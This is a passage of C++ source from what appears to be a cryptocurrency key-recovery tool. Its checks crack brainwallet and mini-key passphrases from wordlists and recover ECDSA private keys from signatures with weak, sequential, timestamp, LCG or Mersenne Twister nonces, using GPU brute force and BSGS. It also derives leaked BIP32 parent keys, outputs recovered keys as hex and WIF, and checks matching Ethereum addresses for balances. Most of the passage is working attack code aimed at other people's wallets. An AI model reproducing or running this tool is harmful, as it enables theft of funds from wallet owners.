        return make_result(14, "K_MUL_D", "k=z*d mod n", true,
                           bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed,
                           "k=z*d: nonce=sighash*privkey (GPU batch)");
    }
    return make_result(14, "K_MUL_D", "k=z*d mod n", false);
}

// ============================================================================
// 16 — MINI_PRIVATE_KEY  (Casascius mini private key format)
//
// Format: 22 or 30 base58 characters starting with 'S'.
// Validity: SHA256(key + "?")[0] == 0x00  (Luhn-style check byte).
// Private key derivation: d = SHA256(key).
//
// Tries candidate keys from RS3_FILE_FUND/mini_private_key_list.txt.
// Each line is validated for the mini key format before use.
// ============================================================================

// Returns true if c is a valid base58 character
// (digits 1-9, uppercase A-Z excluding I and O, lowercase a-z excluding l)
static inline bool is_base58_char(char c) {
    return (c>='1' && c<='9') ||
           (c>='A' && c<='H') ||
           (c>='J' && c<='N') ||
           (c>='P' && c<='Z') ||
           (c>='a' && c<='k') ||
           (c>='m' && c<='z');
}

static VulnResult check_mini_private_key(const std::string& address) {
    const char* wordlist = "RS3_FILE_FUND/mini_private_key_list.txt";
    static const char* HX = "0123456789abcdef";

    std::ifstream ifs(wordlist);
    if (!ifs.is_open())
        return make_result(16, "MINI_PRIVATE_KEY", "Mini Private Key", false);

    std::string line;
    while (std::getline(ifs, line)) {
        while (!line.empty() && (line.back()=='\r' || line.back()=='\n'))
            line.pop_back();
        if (line.empty()) continue;

        // Format checks: must start with 'S', length 22 or 30, all base58
        if (line[0] != 'S') continue;
        if (line.size() != 22 && line.size() != 30) continue;
        bool valid_chars = true;
        for (char c : line) {
            if (!is_base58_char(c)) { valid_chars = false; break; }
        }
        if (!valid_chars) continue;

        // Validity check byte: SHA256(key + "?")[0] must be 0x00
        std::string check_str = line + "?";
        uint8_t check_hash[32];
        brainwallet_sha256((const uint8_t*)check_str.c_str(), check_str.size(), check_hash);
        if (check_hash[0] != 0x00) continue;

        // Private key = SHA256(key)
        uint8_t d_bytes[32];
        brainwallet_sha256((const uint8_t*)line.c_str(), line.size(), d_bytes);

        // Hex-encode
        std::string d_hex(64, '0');
        for (int i = 0; i < 32; i++) {
            d_hex[i*2]   = HX[(d_bytes[i]>>4) & 0xF];
            d_hex[i*2+1] = HX[ d_bytes[i]     & 0xF];
        }

        // Verify d*G == target address (both compressed and uncompressed)
        BrainwalletResult bwr = brainwallet_from_privkey_hex(address, d_hex);
        if (!bwr.privkey_hex.empty()) {
            std::string note = "mini_key=\"" + line + "\"";
            return make_result(16, "MINI_PRIVATE_KEY", "Mini Private Key", true,
                               bwr.privkey_hex, bwr.privkey_wif,
                               bwr.pubkey_compressed, note);
        }
    }
    return make_result(16, "MINI_PRIVATE_KEY", "Mini Private Key", false);
}

// 17 - BRAINWALLET_SHA256  (GPU-accelerated via cuda_brainwallet_sha256)
// All SHA256 computation + secp256k1 scalar mult done in parallel on RTX 3080.
static VulnResult check_brainwallet_sha256(const std::string& address) {
    const char* wordlist = "RS3_FILE_FUND/brainwallet_wordlist.txt";
    BrainwalletResult bwr = cuda_brainwallet_sha256(address, wordlist, 0);
    if (!bwr.privkey_hex.empty()) {
        std::string note = "passphrase=\"" + bwr.phrase + "\"";
        return make_result(17, "BRAINWALLET_SHA256", "Brainwallet SHA256", true,
                           bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(17, "BRAINWALLET_SHA256", "Brainwallet SHA256", false);
}

// 18 - BRAINWALLET_SHA256x2  (GPU-accelerated)
// privkey = SHA256(SHA256(phrase)) — same GPU kernel, double_hash=1
static VulnResult check_brainwallet_sha256x2(const std::string& address) {
    const char* wordlist = "RS3_FILE_FUND/brainwallet_wordlist.txt";
    BrainwalletResult bwr = cuda_brainwallet_sha256(address, wordlist, 1);
    if (!bwr.privkey_hex.empty()) {
        std::string note = "passphrase=\"" + bwr.phrase + "\"";
        return make_result(18, "BRAINWALLET_SHA256x2", "Brainwallet SHA256x2", true,
                           bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(18, "BRAINWALLET_SHA256x2", "Brainwallet SHA256x2", false);
}

// 19 - K_SEQUENTIAL
// Brute-force k = 1..max_k using incremental Jacobian k*G arithmetic.
// For each k: checks x(k*G) == r, then recovers and verifies d.
static VulnResult check_k_sequential(const std::string& address, const std::vector<SigRow>& sigs) {
    static const uint32_t MAX_K = (1u << 20);
    // GPU-accelerated: each signature runs 2^20 threads in parallel on the RTX 3080
    // Limit to first 10 valid signatures (GPU makes this trivial in ms, not minutes)
    int tried = 0;
    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64 || row.s.size() != 64 || row.z.size() != 64)
            continue;
        if (++tried > 10) break;
        BrainwalletResult bwr = cuda_k_sequential(address, row.r, row.s, row.z, MAX_K);
        if (!bwr.privkey_hex.empty()) {
            std::string note = "k sequenziale (k piccolo), txid="
                               + row.txid.substr(0, 16) + "...";
            return make_result(19, "K_SEQUENTIAL", "k Sequenziale", true,
                               bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
        }
    }
    return make_result(19, "K_SEQUENTIAL", "k Sequenziale", false);
}

// ============================================================================
// Keccak-256 (Ethereum's hash, NOT SHA3-256)
// ETH address = keccak256(uncompressed_pubkey[1..64])[12..31]
// ============================================================================

#define SAS_ROTL64(x, n) (((x) << (n)) | ((x) >> (64-(n))))

static void sas_keccak_f1600(uint64_t st[25]) {
    static const uint64_t RC[24] = {
        0x0000000000000001ULL, 0x0000000000008082ULL, 0x800000000000808AULL,
        0x8000000080008000ULL, 0x000000000000808BULL, 0x0000000080000001ULL,
        0x8000000080008081ULL, 0x8000000000008009ULL, 0x000000000000008AULL,
        0x0000000000000088ULL, 0x0000000080008009ULL, 0x000000008000000AULL,
        0x000000008000808BULL, 0x800000000000008BULL, 0x8000000000008089ULL,
        0x8000000000008003ULL, 0x8000000000008002ULL, 0x8000000000000080ULL,
        0x000000000000800AULL, 0x800000008000000AULL, 0x8000000080008081ULL,
        0x8000000000008080ULL, 0x0000000080000001ULL, 0x8000000080008008ULL,
    };
    static const int piln[24] = {
        10,7,11,17,18,3,5,16,8,21,24,4,15,23,19,13,12,2,20,14,22,9,6,1
    };
    static const int rotc[24] = {
        1,3,6,10,15,21,28,36,45,55,2,14,27,41,56,8,25,43,62,18,39,61,20,44
    };
    uint64_t bc[5], t;
    for (int r = 0; r < 24; r++) {
        // Theta
        for (int i = 0; i < 5; i++)
            bc[i] = st[i] ^ st[i+5] ^ st[i+10] ^ st[i+15] ^ st[i+20];
        for (int i = 0; i < 5; i++) {
            t = bc[(i+4)%5] ^ SAS_ROTL64(bc[(i+1)%5], 1);
            for (int j = 0; j < 25; j += 5) st[j+i] ^= t;
        }
        // Rho + Pi (combined)
        t = st[1];
        for (int i = 0; i < 24; i++) {
            int j = piln[i];
            bc[0] = st[j];
            st[j] = SAS_ROTL64(t, rotc[i]);
            t = bc[0];
        }
        // Chi
        for (int j = 0; j < 25; j += 5) {
            for (int i = 0; i < 5; i++) bc[i] = st[j+i];
            for (int i = 0; i < 5; i++) st[j+i] ^= (~bc[(i+1)%5]) & bc[(i+2)%5];
        }
        // Iota
        st[0] ^= RC[r];
    }
}

// Keccak-256: Ethereum padding byte 0x01 (NOT SHA3's 0x06)
static void sas_keccak256(const uint8_t* in, size_t len, uint8_t out[32]) {
    const int RATE = 136;  // 1088 bits for Keccak-256
    uint64_t st[25] = {};
    size_t i = 0;
    while (i + (size_t)RATE <= len) {
        for (int j = 0; j < RATE/8; j++) {
            uint64_t w = 0;
            for (int b = 0; b < 8; b++) w |= ((uint64_t)in[i + j*8 + b]) << (b*8);
            st[j] ^= w;
        }
        sas_keccak_f1600(st);
        i += RATE;
    }
    uint8_t pad[136] = {};
    size_t rem = len - i;
    memcpy(pad, in + i, rem);
    pad[rem]      = 0x01;         // Keccak padding (not 0x06)
    pad[RATE - 1] |= 0x80;
    for (int j = 0; j < RATE/8; j++) {
        uint64_t w = 0;
        for (int b = 0; b < 8; b++) w |= ((uint64_t)pad[j*8+b]) << (b*8);
        st[j] ^= w;
    }
    sas_keccak_f1600(st);
    for (int j = 0; j < 4; j++)
        for (int b = 0; b < 8; b++) out[j*8+b] = (uint8_t)(st[j] >> (b*8));
}

// ============================================================================
// Ethereum JSON-RPC helpers (free public endpoints, no API key required)
// ============================================================================

static size_t sas_eth_write_cb(void* contents, size_t size, size_t nmemb, void* userp) {
    size_t total = size * nmemb;
    std::string* buf = static_cast<std::string*>(userp);
    buf->append(static_cast<char*>(contents), total);
    return total;
}

// POST a JSON-RPC request to public ETH endpoints; returns raw response body.
static std::string eth_rpc_call(const std::string& json_body) {
    static const char* ENDPOINTS[] = {
        "https://eth.llamarpc.com",
        "https://cloudflare-eth.com",
        "https://rpc.ankr.com/eth",
        nullptr
    };
    for (int ep = 0; ENDPOINTS[ep]; ep++) {
        CURL* curl = curl_easy_init();
        if (!curl) continue;
        std::string resp;
        struct curl_slist* hdrs = nullptr;
        hdrs = curl_slist_append(hdrs, "Content-Type: application/json");
        curl_easy_setopt(curl, CURLOPT_URL, ENDPOINTS[ep]);
        curl_easy_setopt(curl, CURLOPT_POST, 1L);
        curl_easy_setopt(curl, CURLOPT_POSTFIELDS, json_body.c_str());
        curl_easy_setopt(curl, CURLOPT_HTTPHEADER, hdrs);
        curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, sas_eth_write_cb);
        curl_easy_setopt(curl, CURLOPT_WRITEDATA, &resp);
        curl_easy_setopt(curl, CURLOPT_TIMEOUT, 10L);
        curl_easy_setopt(curl, CURLOPT_CONNECTTIMEOUT, 5L);
        curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 1L);
        curl_easy_setopt(curl, CURLOPT_USERAGENT, "Precision/1.0");
        CURLcode rc = curl_easy_perform(curl);
        curl_slist_free_all(hdrs);
        curl_easy_cleanup(curl);
        if (rc == CURLE_OK && !resp.empty()) return resp;
    }
    return "";
}

// Returns number of outgoing transactions (-1 on API failure, 0 if address unused)
static int64_t eth_get_tx_count(const std::string& eth_addr) {
    std::string body = "{\"jsonrpc\":\"2.0\",\"method\":\"eth_getTransactionCount\",\"params\":[\""
                       + eth_addr + "\",\"latest\"],\"id\":1}";
    std::string resp = eth_rpc_call(body);
    if (resp.empty()) return -1;
    size_t pos = resp.find("\"result\":");
    if (pos == std::string::npos) return -1;
    pos += 9;
    while (pos < resp.size() && (resp[pos] == ' ' || resp[pos] == '"')) pos++;
    if (pos + 2 < resp.size() && resp[pos] == '0' && resp[pos+1] == 'x') {
        pos += 2;
        int64_t val = 0;
        while (pos < resp.size()) {
            char c = resp[pos++];
            if      (c >= '0' && c <= '9') val = val*16 + (c-'0');
            else if (c >= 'a' && c <= 'f') val = val*16 + (c-'a'+10);
            else if (c >= 'A' && c <= 'F') val = val*16 + (c-'A'+10);
            else break;
        }
        return val;
    }
    return 0;
}

// Returns ETH balance as "0x..." hex string (wei), "0x0" on error/not found
static std::string eth_get_balance(const std::string& eth_addr) {
    std::string body = "{\"jsonrpc\":\"2.0\",\"method\":\"eth_getBalance\",\"params\":[\""
                       + eth_addr + "\",\"latest\"],\"id\":1}";
    std::string resp = eth_rpc_call(body);
    if (resp.empty()) return "0x0";
    size_t pos = resp.find("\"result\":");
    if (pos == std::string::npos) return "0x0";
    pos += 9;
    while (pos < resp.size() && resp[pos] == ' ') pos++;
    if (pos < resp.size() && resp[pos] == '"') pos++;
    size_t end = pos;
    while (end < resp.size() && resp[end] != '"' && resp[end] != ',' && resp[end] != '}') end++;
    return resp.substr(pos, end - pos);
}

// ============================================================================
// 8 — DUPLICATE_Z_CROSS
// Detects if the same sighash z appears in two or more of our address's
// signatures.  (True cross-address detection requires a global z-database;
// within a single-address scan we check for z duplicates across inputs/txids.)
// ============================================================================

static VulnResult check_duplicate_z_cross(const std::vector<SigRow>& sigs) {
    std::map<std::string, size_t> z_map;   // z_hex → first occurrence index
    for (size_t i = 0; i < sigs.size(); i++) {
        const auto& row = sigs[i];
        if (row.z.empty() || row.z.size() != 64) continue;
        auto it = z_map.find(row.z);
        if (it != z_map.end()) {
            const auto& first = sigs[it->second];
            std::string note = "DUPLICATE_Z: z=" + row.z.substr(0,16)
                             + "... txid1=" + first.txid.substr(0,12)
                             + "..#" + std::to_string(first.input_idx)
                             + " txid2=" + row.txid.substr(0,12)
                             + "..#" + std::to_string(row.input_idx);
            return make_result(8, "DUPLICATE_Z_CROSS", "Z Duplicato Cross-Address",
                               true, "", "", row.pubkey, note);
        }
        z_map[row.z] = i;
    }
    return make_result(8, "DUPLICATE_Z_CROSS", "Z Duplicato Cross-Address", false);
}

// ============================================================================
// 22 — CROSSCHAIN_ETH
// Derives the Ethereum address from each unique pubkey and queries the ETH
// blockchain.  If the ETH address has balance or transactions, the same
// private key controls wallets on both Bitcoin and Ethereum.
//
// ETH address derivation:
//   uncompressed_pubkey = 04 || X || Y   (65 bytes)
//   eth_addr = keccak256(pubkey[1..64])[12..31]   (last 20 bytes)
// ============================================================================

static VulnResult check_crosschain_eth(const std::string& address,
                                        const std::vector<SigRow>& sigs) {
    std::set<std::string> seen_pubkeys;
    for (const auto& row : sigs) {
        if (row.pubkey.empty()) continue;
        if (!seen_pubkeys.insert(row.pubkey).second) continue;  // deduplicate

        // Obtain uncompressed pubkey (65 bytes = 130 hex chars) using existing
        // secp256k1 point decompression already in the project.
        ParsedInput pi;
        if (!parse_input(row.pubkey, pi)) continue;
        AddressSet as = generate_partial_addresses(pi);
        if (as.pub_uncompressed.size() != 130) continue;

        // Parse hex → bytes
        uint8_t pub_bytes[65];
        const char* ph = as.pub_uncompressed.c_str();
        for (int i = 0; i < 65; i++) {
            char hi = ph[i*2], lo = ph[i*2+1];
            int hv = (hi>='0'&&hi<='9') ? hi-'0' : (hi>='a'&&hi<='f') ? hi-'a'+10 : hi-'A'+10;
            int lv = (lo>='0'&&lo<='9') ? lo-'0' : (lo>='a'&&lo<='f') ? lo-'a'+10 : lo-'A'+10;
            pub_bytes[i] = (uint8_t)((hv<<4)|lv);
        }

        // keccak256 of the 64-byte payload (skip 0x04 prefix)
        uint8_t khash[32];
        sas_keccak256(pub_bytes + 1, 64, khash);

        // ETH address = last 20 bytes formatted as 0x + 40 hex chars
        static const char* HX = "0123456789abcdef";
        char eth_addr[43] = "0x";
        for (int i = 12; i < 32; i++) {
            eth_addr[2 + (i-12)*2]     = HX[(khash[i]>>4) & 0xF];
            eth_addr[2 + (i-12)*2 + 1] = HX[khash[i] & 0xF];
        }
        eth_addr[42] = '\0';
        std::string eth_str(eth_addr);

        // Query ETH blockchain
        int64_t    tx_count = eth_get_tx_count(eth_str);
        std::string balance  = eth_get_balance(eth_str);

        bool active = (tx_count > 0) ||
                      (!balance.empty() && balance != "0x0" &&
                       balance != "0x" && balance != "0x00");
        if (active) {
            std::string note = "CROSSCHAIN_ETH: ETH=" + eth_str
                             + " txcount=" + std::to_string(tx_count)
                             + " balance=" + balance
                             + " (BTC=" + address + ")";
            return make_result(22, "CROSSCHAIN_ETH", "Cross-Chain Ethereum",
                               true, "", "", row.pubkey, note);
        }
    }
    return make_result(22, "CROSSCHAIN_ETH", "Cross-Chain Ethereum", false);
}

// ============================================================================
// 28 — WEAK_R_BSGS
// For each WEAK_R signature (b >= WEAK_R_THRESHOLD_BITS leading zero bits),
// runs Baby-Step Giant-Step ECDLP with m = 2^min(b,18) on the GPU/CPU.
// Searches nonce k in [1, m²] = [1, 2^(2*baby_bits)].
// ============================================================================

static VulnResult check_weak_r_bsgs(const std::string& address,
                                      const std::vector<SigRow>& sigs) {
    for (const auto& row : sigs) {
        if (row.z.empty() || row.r.size() != 64) continue;
        int b = leading_zero_bits_hex(row.r);
        if (b < WEAK_R_THRESHOLD_BITS) continue;   // not weak enough for BSGS
        int baby_bits = std::min(b, 18);
        BrainwalletResult bwr = cuda_bsgs_weak_r(address, row.r, row.s, row.z, baby_bits);
        if (!bwr.privkey_hex.empty()) {
            std::string note = "WEAK_R_BSGS: k<2^" + std::to_string(2*baby_bits)
                             + " txid=" + row.txid.substr(0,16) + "...";
            return make_result(28, "WEAK_R_BSGS", "WEAK_R + BSGS sub-range",
                               true, bwr.privkey_hex, bwr.privkey_wif,
                               bwr.pubkey_compressed, note);
        }
    }
    return make_result(28, "WEAK_R_BSGS", "WEAK_R + BSGS sub-range", false);
}

// ============================================================================
// 15 — BIP32_PARENT_LEAK
// Reads external data from RS3_FILE_FUND/bip32_parent_data.txt:
//   XPUB=xpub6...
//   CHILD_PRIVKEY=<64 hex>
//   CHILD_INDEX=<decimal>
// Computes parent_privkey = child_privkey - IL mod N  (non-hardened derivation).
// ============================================================================
static VulnResult check_bip32_parent_leak(const std::string& address) {
    const char* datafile = "RS3_FILE_FUND/bip32_parent_data.txt";
    std::ifstream ifs(datafile);
    if (!ifs.is_open())
        return make_result(15, "BIP32_PARENT_LEAK", "BIP32 Parent Key Leak", false);

    std::string xpub, child_privkey_hex;
    uint32_t child_index = 0;

    std::string line;
    while (std::getline(ifs, line)) {
        while (!line.empty() && (line.back() == '\r' || line.back() == '\n')) line.pop_back();
        if (line.rfind("XPUB=", 0) == 0)          xpub             = line.substr(5);
        else if (line.rfind("CHILD_PRIVKEY=", 0) == 0) child_privkey_hex = line.substr(14);
        else if (line.rfind("CHILD_INDEX=", 0) == 0)   child_index  = (uint32_t)std::stoul(line.substr(12));
    }

    if (xpub.empty() || child_privkey_hex.empty())
        return make_result(15, "BIP32_PARENT_LEAK", "BIP32 Parent Key Leak", false);

    BrainwalletResult bwr = brainwallet_bip32_parent_leak(address, xpub, child_privkey_hex, child_index);
    if (!bwr.privkey_hex.empty()) {
        std::string note = "xpub=" + xpub.substr(0, 20) + "... child_index=" + std::to_string(child_index);
        return make_result(15, "BIP32_PARENT_LEAK", "BIP32 Parent Key Leak",
            true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(15, "BIP32_PARENT_LEAK", "BIP32 Parent Key Leak", false);
}

// ============================================================================
// 25 — JACOBIAN_COORD
// Detects anomalous signatures that may arise from Jacobian coordinate bugs:
//   A) r == Gx  →  k=1 used (fixed base-point scalar), recover d directly.
//   B) Two or more R values share the same 128-bit prefix  →  projective Z
//      factor not randomized (deterministic Jacobian representation bug).
// ============================================================================
static VulnResult check_jacobian_coord(const std::string& address,
                                        const std::vector<SigRow>& sigs) {
    // secp256k1 generator point x-coordinate (big-endian 64 hex chars)
    static const char GX[] =
        "79be667ef9dcbbac55a06295ce870b07029bfcdb2dce28d959f2815b16f81798";

    // Check A: r == Gx  →  k=1  →  recover d via cuda_k_sequential(max_k=1)
    for (const auto& row : sigs) {
        if (row.r.size() != 64 || row.s.size() != 64 || row.z.empty()) continue;
        std::string r_lc = row.r;
        for (auto& c : r_lc) c = (char)tolower((unsigned char)c);
        if (r_lc == GX) {
            BrainwalletResult bwr = cuda_k_sequential(address, row.r, row.s, row.z, 1u);
            if (!bwr.privkey_hex.empty()) {
                return make_result(25, "JACOBIAN_COORD", "Jacobian Coord Manipulation",
                    true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed,
                    "r==Gx: k=1 (k equals G scalar); txid=" + row.txid.substr(0,16) + "...");
            }
        }
    }

    // Check B: 2+ R values share the same 16-byte (128-bit) prefix.
    // For uniform random k, P(collision for any 2 values) ≈ 2^{-128}, so any
    // match strongly indicates a fixed Jacobian Z-factor (deterministic coords).
    {
        std::map<std::string, size_t> prefix_map;
        for (size_t i = 0; i < sigs.size(); i++) {
            if (sigs[i].r.size() != 64) continue;
            std::string prefix = sigs[i].r.substr(0, 32); // 16 bytes = 32 hex chars
            auto it = prefix_map.find(prefix);
            if (it != prefix_map.end()) {
                std::string note =
                    "R prefix collision (16B): " + prefix.substr(0, 8) + "..."
                    + " txid1=" + sigs[it->second].txid.substr(0, 12)
                    + " txid2=" + sigs[i].txid.substr(0, 12)
                    + " (fixed Jacobian Z-factor suspected)";
                return make_result(25, "JACOBIAN_COORD", "Jacobian Coord Manipulation",
                    true, "", "", sigs[i].pubkey, note);
            }
            prefix_map[prefix] = i;
        }
    }

    return make_result(25, "JACOBIAN_COORD", "Jacobian Coord Manipulation", false);
}

// ============================================================================
// 20 — WARPWALLET: scrypt+PBKDF2 passphrase-to-privkey scheme
// Config file: RS3_FILE_FUND/warpwallet_data.txt
//   WORDLIST=path/to/wordlist.txt
//   SALT=user@example.com        (optional, default empty)
// ============================================================================
static VulnResult check_warpwallet(const std::string& address) {
    const char* config_file = "RS3_FILE_FUND/warpwallet_data.txt";
    std::string wordlist_path;
    std::string salt;
    uint64_t scrypt_n = 262144;
    uint32_t scrypt_r = 8;

    std::ifstream cfg(config_file);
    if (cfg.is_open()) {
        std::string line;
        while (std::getline(cfg, line)) {
            while (!line.empty() && (line.back()=='\r'||line.back()=='\n')) line.pop_back();
            if      (line.rfind("WORDLIST=", 0) == 0) wordlist_path = line.substr(9);
            else if (line.rfind("SALT=",     0) == 0) salt          = line.substr(5);
            else if (line.rfind("SCRYPT_N=", 0) == 0) scrypt_n      = (uint64_t)std::stoull(line.substr(9));
            else if (line.rfind("SCRYPT_R=", 0) == 0) scrypt_r      = (uint32_t)std::stoul(line.substr(9));
        }
    }
    if (wordlist_path.empty()) wordlist_path = "RS3_FILE_FUND/wordlist.txt";

    std::ifstream wl(wordlist_path);
    if (!wl.is_open())
        return make_result(20, "WARPWALLET", "WarpWallet", false);

    std::string phrase;
    while (std::getline(wl, phrase)) {
        while (!phrase.empty() && (phrase.back()=='\r'||phrase.back()=='\n')) phrase.pop_back();
        if (phrase.empty()) continue;
        BrainwalletResult bwr = brainwallet_warpwallet(address, phrase, salt, scrypt_n, scrypt_r, 1);
        if (!bwr.privkey_hex.empty()) {
            std::string note = "WarpWallet passphrase=\"" + phrase + "\""
                             + (salt.empty() ? "" : " salt=\"" + salt + "\"");
            return make_result(20, "WARPWALLET", "WarpWallet",
                true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
        }
    }
    return make_result(20, "WARPWALLET", "WarpWallet", false);
}

// ============================================================================
// 24 — K_FROM_LCG: Linear Congruential Generator nonce detection (host-side algebra)
// ============================================================================
static VulnResult check_k_from_lcg(const std::string& address,
                                     const std::vector<SigRow>& sigs) {
    std::vector<std::string> rs, ss, zs;
    for (const auto& row : sigs) {
        if (row.r.size() == 64 && row.s.size() == 64 && !row.z.empty()) {
            rs.push_back(row.r);
            ss.push_back(row.s);
            zs.push_back(row.z);
        }
    }
    if (rs.size() < 2)
        return make_result(24, "K_FROM_LCG", "k da LCG", false);

    BrainwalletResult bwr = cuda_k_from_lcg(address, rs, ss, zs);
    if (!bwr.privkey_hex.empty()) {
        std::string note = bwr.phrase;
        return make_result(24, "K_FROM_LCG", "k da LCG",
            true, bwr.privkey_hex, bwr.privkey_wif, bwr.pubkey_compressed, note);
    }
    return make_result(24, "K_FROM_LCG", "k da LCG", false);
}

// ============================================================================
// 12 — K_XOR_Z: nonce k = d XOR z  (algebraic, no EC mult, GPU)
// ============================================================================
static VulnResult check_k_xor_z(const std::string& address,
                                  const std::vector<SigRow>& sigs) {
    for (const auto& row : sigs) {
        if (row.r.size() != 64 || row.s.size() != 64 || row.z.empty()) continue;
        BrainwalletResult bwr = cuda_k_xor_z(address, row.r, row.s, row.z, 1u << 20);
        if (!bwr.privkey_hex.empty()) {
            std::string note = "k=d XOR z; txid=" + row.txid.substr(0,16) + "...";
            return make_result(12, "K_XOR_Z", "k=d XOR z",
                               true, bwr.privkey_hex, bwr.privkey_wif,
                               bwr.pubkey_compressed, note);
        }
    }
    return make_result(12, "K_XOR_Z", "k=d XOR z", false);
}

// ============================================================================
// 21 — K_TIMESTAMP: nonce k = Unix timestamp (full 32-bit brute force, GPU)
// ============================================================================
static VulnResult check_k_timestamp(const std::string& address,
                                      const std::vector<SigRow>& sigs) {
    for (const auto& row : sigs) {
        if (row.r.size() != 64 || row.s.size() != 64 || row.z.empty()) continue;
        BrainwalletResult bwr = cuda_k_timestamp(address, row.r, row.s, row.z);
        if (!bwr.privkey_hex.empty()) {
            std::string note = bwr.phrase.empty()
                               ? "k=timestamp"
                               : bwr.phrase + "; txid=" + row.txid.substr(0,16) + "...";
            return make_result(21, "K_TIMESTAMP", "k da Timestamp",
                               true, bwr.privkey_hex, bwr.privkey_wif,
                               bwr.pubkey_compressed, note);
        }
    }
    return make_result(21, "K_TIMESTAMP", "k da Timestamp", false);
}

// ============================================================================
// 26 — K_FROM_MT: Mersenne Twister MT19937 nonce recovery
// ============================================================================
// Strategy: k is built from 8 consecutive 32-bit MT19937 outputs (big-endian).
// Load RS3_FILE_FUND/mt_nonces.txt (format: txid:input_idx:k_hex64) with known
// nonces recovered by other means. Untemper each 32-bit chunk to recover the
// raw MT state. Twist the state and generate the next 624 output words, form
// k candidates (groups of 8), compute d = (s*k-z)*r^{-1} mod n for each
// candidate vs every unmatched signature, then batch-check on GPU.

namespace {

static const uint32_t MT_N_W  = 624;
static const uint32_t MT_M_W  = 397;
static const uint32_t MT_A_W  = 0x9908B0DFu;
static const uint32_t MT_B_W  = 0x9D2C5680u;
static const uint32_t MT_C_W  = 0xEFC60000u;

static uint32_t mt_untemper_word(uint32_t y) {
    // Reverse step 4: y ^= (y >> 18)  [self-inverse: top 18 bits unchanged]
    y ^= (y >> 18);
    // Reverse step 3: y ^= (y << 15) & MT_C_W  [self-inverse: source bits unaffected by mask]
    y ^= (y << 15) & MT_C_W;
    // Reverse step 2: y ^= (y << 7) & MT_B_W  [4 iterations for full 32-bit coverage]
    uint32_t t = y;
    t = y ^ ((t << 7) & MT_B_W);
    t = y ^ ((t << 7) & MT_B_W);
    t = y ^ ((t << 7) & MT_B_W);
    t = y ^ ((t << 7) & MT_B_W);
    y = t;
    // Reverse step 1: y ^= (y >> 11)  [2 iterations for full 32-bit coverage]
    t = y;
    t = y ^ (t >> 11);
    t = y ^ (t >> 11);
    y = t;
    return y;
}

static uint32_t mt_temper_word(uint32_t y) {
    y ^= (y >> 11);
    y ^= (y << 7)  & MT_B_W;
    y ^= (y << 15) & MT_C_W;
    y ^= (y >> 18);
    return y;
}

static void mt_twist_state(uint32_t state[MT_N_W]) {
    for (uint32_t i = 0; i < MT_N_W; i++) {
        uint32_t x = (state[i] & 0x80000000u)
                   | (state[(i + 1) % MT_N_W] & 0x7FFFFFFFu);
        state[i] = state[(i + MT_M_W) % MT_N_W]
                 ^ (x >> 1)
                 ^ ((x & 1u) ? MT_A_W : 0u);
    }
}

// d = (s*k - z) * r^{-1}  mod n
static std::string mt_recover_d(const SigRow& sig, const u256 k_val) {
    u256 s_val, z_val, r_val, sk, sk_z, r_inv, d_val;
    if (!parse_hex_u256(sig.s, s_val)) return "";
    if (!parse_hex_u256(sig.z, z_val)) return "";
    if (!parse_hex_u256(sig.r, r_val)) return "";
    if (u256_is_zero(r_val))           return "";
    if (u256_is_zero(k_val))           return "";
    mulmod_n(s_val, k_val, sk);
    submod_n(sk, z_val, sk_z);
    invmod_n(r_val, r_inv);
    mulmod_n(sk_z, r_inv, d_val);
    if (u256_is_zero(d_val)) return "";
    return u256_to_hex(d_val);
}

} // anonymous namespace

static VulnResult check_k_from_mt(const std::string& address,
                                    const std::vector<SigRow>& sigs) {
    // Input file: one line per known nonce:  txid:input_idx:k_hex64
    const std::string nonce_file = "RS3_FILE_FUND/mt_nonces.txt";

    // --- Load known nonces --------------------------------------------------
    std::map<std::string, std::string> known_nonces; // "txid:idx" -> k_hex
    {
        std::ifstream f(nonce_file);
        if (!f.is_open()) {
            VulnResult r = make_result(26, "K_FROM_MT", "k da Mersenne Twister", false);
            r.note = "Crea " + nonce_file + " con righe: txid:idx:k_hex64";
            return r;
        }
        std::string line;
        while (std::getline(f, line)) {
            while (!line.empty() && (line.back() == '\r' || line.back() == '\n'))
                line.pop_back();
            if (line.empty() || line[0] == '#') continue;
            auto c1 = line.find(':');
            if (c1 == std::string::npos) continue;
            auto c2 = line.find(':', c1 + 1);
            if (c2 == std::string::npos) continue;
            std::string k_hex = line.substr(c2 + 1);
            if (k_hex.size() != 64) continue;
            for (auto& c : k_hex) c = tolower((unsigned char)c);
            known_nonces[line.substr(0, c1) + ":" + line.substr(c1 + 1, c2 - c1 - 1)] = k_hex;
        }
    }
    if (known_nonces.empty()) {
        VulnResult r = make_result(26, "K_FROM_MT", "k da Mersenne Twister", false);
        r.note = "mt_nonces.txt vuoto";
        return r;
    }

    // --- Match known nonces to collected signatures -------------------------
    struct MatchedK { int sig_idx; std::string k_hex; };
    std::vector<MatchedK> matched;
    for (size_t i = 0; i < sigs.size(); i++) {
        std::string key = sigs[i].txid + ":" + std::to_string(sigs[i].input_idx);
        auto it = known_nonces.find(key);
        if (it != known_nonces.end())
            matched.push_back({(int)i, it->second});
    }
    if (matched.empty()) {
        VulnResult r = make_result(26, "K_FROM_MT", "k da Mersenne Twister", false);
        r.note = "Nessuna corrispondenza txid:idx nel file";
        return r;
    }

    // --- Reconstruct MT state from untempered words -------------------------
    // Assume consecutive nonces start at MT state word 0.
    // Each 256-bit k = 8 consecutive 32-bit MT outputs (big-endian).
    uint32_t mt_state[MT_N_W] = {};
    size_t n_words = 0;
    for (size_t m = 0; m < matched.size() && n_words < MT_N_W; m++) {
        const std::string& kh = matched[m].k_hex;
        for (int w = 0; w < 8 && n_words < MT_N_W; w++, n_words++) {
            std::string chunk = kh.substr(w * 8, 8);
            uint32_t raw = (uint32_t)strtoul(chunk.c_str(), nullptr, 16);
            mt_state[n_words] = mt_untemper_word(raw);
        }
    }

    // --- Generate next 624 output words ------------------------------------
    mt_twist_state(mt_state);
    uint32_t outputs[MT_N_W];
    for (uint32_t i = 0; i < MT_N_W; i++)
